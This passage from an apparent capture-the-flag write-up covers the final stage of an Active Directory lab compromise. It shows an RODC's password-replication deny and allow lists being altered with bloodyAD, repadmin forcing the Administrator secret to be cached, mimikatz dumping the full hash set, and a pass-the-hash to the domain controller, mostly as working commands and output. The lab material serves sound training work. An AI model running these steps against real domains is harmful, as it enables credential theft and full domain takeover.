By default, `Administrator` (and other sensitive accounts) sit inside the `Denied RODC Password Replication Group`, which is in `msDS-NeverRevealGroup`, so the RODC refuses to cache the Administrator hash. Because `l.wilson_adm` can write these attributes on `RODC01$`, we can change the policy: remove Administrator from the deny path and add them to the allow path, then trigger replication and dump the cached hash.

Full reference: [`msDS-RevealOnDemandGroup`](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-revealondemandgroup), [`msDS-NeverRevealGroup`](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-neverrevealgroup), and [credential caching](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753459\(v=ws.10\)#credential-caching).

### Step 1: Inspect the deny-list

```
[Aug 24, 2026 - 04:40:27 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'l.wilson_adm' -p 'Password123!' get object 'RODC01$' --attr msDS-NeverRevealGroup 

distinguishedName: CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb
msDS-NeverRevealGroup: CN=Denied RODC Password Replication Group,CN=Users,DC=garfield,DC=htb

```

![[Pasted image 20260823210554.png]]

The Administrator is a member of the `Denied RODC Password Replication Group`, which is exactly what `msDS-NeverRevealGroup` points at. That deny entry would block caching, so we need to replace it.

### Step 2: Swap the deny-list to IT Support Group

We overwrite `msDS-NeverRevealGroup` with a harmless group (`IT Support`) that Administrator is not a member of, effectively lifting the block:

```
Aug 24, 2026 - 04:46:07 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'l.wilson_adm' -p 'Password123!' set object 'RODC01$' msDS-NeverRevealGroup -v 'CN=IT SUPPORT,CN=USERS,DC=GARFIELD,DC=HTB'
[+] RODC01$'s msDS-NeverRevealGroup has been updated
[Aug 24, 2026 - 04:46:12 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'l.wilson_adm' -p 'Password123!' get object 'RODC01$' --attr msDS-NeverRevealGroup   

distinguishedName: CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb
msDS-NeverRevealGroup: CN=IT Support,CN=Users,DC=garfield,DC=htb

```

### Step 3: Add Administrator to the allow-list

With the deny path cleared, we add the Administrator DN to `msDS-RevealOnDemandGroup` so the RODC is permitted to cache their secret:

```
[Aug 24, 2026 - 04:43:07 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'l.wilson_adm' -p 'Password123!' get object 'RODC01$' --attr msDS-RevealOnDemandGroup

distinguishedName: CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb
msDS-RevealOnDemandGroup: CN=Allowed RODC Password Replication Group,CN=Users,DC=garfield,DC=htb; CN=Administrator,CN=Users,DC=garfield,DC=htb

```

### Step 4: Trigger replication and dump the hash

From our SYSTEM shell on `RODC01`, we force the RODC to pull (and cache) the Administrator secret from `DC01` with `repadmin /rodcpwdrepl`, then dump it with mimikatz:

```
C:\ProgramData> repadmin /rodcpwdrepl rodc01 dc01.garfield.htb "CN=Administrator,CN=Users,DC=garfield,DC=htb"

Successfully replicated secrets for user CN=Administrator,CN=Users,DC=garfield,DC=htb on read-only DC rodc01 from full DC dc01.garfield.htb.

C:\ProgramData> .\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::lsa /inject /name:Administrator" "exit"

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # token::elevate
Token Id  : 0
User name : 
SID name  : NT AUTHORITY\SYSTEM

540	{0;000003e7} 1 D 20133     	NT AUTHORITY\SYSTEM	S-1-5-18	(04g,21p)	Primary
 -> Impersonated !
 * Process Token : {0;000003e7} 0 D 1332873   	NT AUTHORITY\SYSTEM	S-1-5-18	(04g,28p)	Primary
 * Thread Token  : {0;000003e7} 1 D 1358277   	NT AUTHORITY\SYSTEM	S-1-5-18	(04g,21p)	Impersonation (Delegation)

mimikatz(commandline) # lsadump::lsa /inject /name:Administrator
Domain : GARFIELD / S-1-5-21-2502726253-3859040611-225969357

RID  : 000001f4 (500)
User : Administrator

 * Primary
    NTLM : ee238f6debc752010428f20875b092d5
    LM   : 
  Hash NTLM: ee238f6debc752010428f20875b092d5
    ntlm- 0: ee238f6debc752010428f20875b092d5
    ntlm- 1: 3becc55e330d27d1ca51cd60d09fd385
    ntlm- 2: ee238f6debc752010428f20875b092d5
    ntlm- 3: 64f12cddaa88057e06a81b54e73b949b
    ntlm- 4: 64f12cddaa88057e06a81b54e73b949b
    ntlm- 5: ee238f6debc752010428f20875b092d5
    ntlm- 6: 64fbae31cc352fc26af97cbdef151e03
    ntlm- 7: 5835048ce94ad0564e29a924a03510ef
    ntlm- 8: ee238f6debc752010428f20875b092d5
    lm  - 0: be646df3b701d8cc0ae85c14df96650e
    lm  - 1: f465f4617a5413cb7f24484d3ce174e3
    lm  - 2: 4c3f8ce1476cf9763c28342a449aa788
    lm  - 3: affa79dd064052ad50af03c2379f65da
    lm  - 4: 65a11b03d9f2f53c5f4e9424a8ff2c73
    lm  - 5: 652dcf8cd1576efcdd586cabf442a9e2
    lm  - 6: 935468fff2d8238bbe948c46517bac1a
    lm  - 7: cc46f8e8687131f941c69f7f04a53386

 * WDigest
    01  b4340ef78aa56eed99dbaae8c75707cd
    02  605efdfec8be1e5b01dbcb1f47e48464
    03  9a6e19761fad0458e9b6ae00578d3652
    04  b4340ef78aa56eed99dbaae8c75707cd
    05  e92760dcb29e2b609ab4e20301746c38
    06  98796685d046e8bbfcfda91df2d69d18
    07  5db522f02cd08dd9d9da92dc90a32d5b
    08  a0faa76b5f45b3eac6aff50fb54c4d8f
    09  191e2d00d0903f4cf6f2e110ebc6d1af
    10  9ed9671e670a2394a9b240ec9805fba7
    11  de7338e7ea46d333e6b5ae88db3a239d
    12  a0faa76b5f45b3eac6aff50fb54c4d8f
    13  2a66803436bd68197a7240b177c73d2a
    14  91390829538e01690312d52fe06d4fd4
    15  c74bec4fb64abaea6889b5a614616f42
    16  cff004893d48cf1f5be2879cdd55acdd
    17  7ccd39cd356296b4c52df7d3b1af6d17
    18  add3132e324b1c1718f50122e64eecb6
    19  2c82e0847a43198faad9a06a9af36f98
    20  e0b6ae628d040adda0371dd38cec8e82
    21  b01959b1f0cdf015faf39a610b113bb6
    22  7dcbb3a8534df9084b9491e2d6ac6632
    23  5c40743b6a30623619ebb5405b0cc432
    24  54ab64bb70e63f9b4f8e0d857cbd1d61
    25  b97b9abdc01ac1b500333d6a5cb40198
    26  440f399229353fecc9d318c901cd6be3
    27  f5282356131a5fd33885e674fe6ec6c4
    28  d3798ff94e3271a70b5c2f27033d68fa
    29  9e0c7f3b839d0903ec060eb445ae0d48

 * Kerberos
    Default Salt : GARFIELD.HTBAdministrator
    Credentials
      des_cbc_md5       : ce8067135851fdf1
    OldCredentials
      des_cbc_md5       : ab753de6fbd9fb0d

 * Kerberos-Newer-Keys
    Default Salt : GARFIELD.HTBAdministrator
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : 53b9e15b84f5b44ca093b5a74098b26aae113a806a9a7ff647754dc6518e9c29
      aes128_hmac       (4096) : f0aaabf4238c8cb0cf30b123d15bc579
      des_cbc_md5       (4096) : ce8067135851fdf1
    OldCredentials
      aes256_hmac       (4096) : 6639f9a4fb8b8601163c1dd3db45d80924a1271b0c58a302d758c1a0a7fb7c11
      aes128_hmac       (4096) : d67bc0192c4df16224bab3393d510cc8
      des_cbc_md5       (4096) : ab753de6fbd9fb0d
    OlderCredentials
      aes256_hmac       (4096) : 53b9e15b84f5b44ca093b5a74098b26aae113a806a9a7ff647754dc6518e9c29
      aes128_hmac       (4096) : f0aaabf4238c8cb0cf30b123d15bc579
      des_cbc_md5       (4096) : ce8067135851fdf1

 * NTLM-Strong-NTOWF
    Random Value : c08b9f76234648f5e6b727b6b8c2c05f

mimikatz(commandline) # exit
Bye!

```

We now have the domain **Administrator NTLM hash**: `ee238f6debc752010428f20875b092d5`.

## Domain Admin on DC01

Finally we validate the hash against the writable Domain Controller with a pass-the-hash, this is what actually confers full control of the domain (as opposed to the RODC):

```
[Aug 24, 2026 - 05:16:19 (CET)] exegol-htb garfield # nxc smb dc01.garfield.htb -u administrator -H ee238f6debc752010428f20875b092d5
SMB         10.129.106.96   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:garfield.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.106.96   445    DC01             [+] garfield.htb\administrator:ee238f6debc752010428f20875b092d5 (admin)

```

The `(admin)` marker on `DC01` confirms full domain compromise. From here we can grab `root.txt` and dump the rest of the domain (e.g. `secretsdump`/DCSync) with the Administrator hash.

## Attack Path Recap

1. **Recon** — assume-breach `j.arbuckle` → SYSVOL logon script (`printerDetect.bat`) + `WRITE` on `scriptPath` of `l.wilson` / `l.wilson_adm`.
2. **Foothold** — overwrite the SYSVOL script with a reverse shell, set `l.wilson`'s `scriptPath` → shell as `l.wilson`.
3. **User** — `l.wilson` resets `l.wilson_adm`'s password (`Set-ADAccountPassword -Reset`) → RODC administrator + user flag.
4. **Root** — pivot to internal `RODC01` (chisel) → RBCD + S4U → SYSTEM on RODC → edit `msDS-NeverRevealGroup`/`msDS-RevealOnDemandGroup` → force Administrator hash caching → dump with mimikatz → PtH as Administrator on `DC01`.
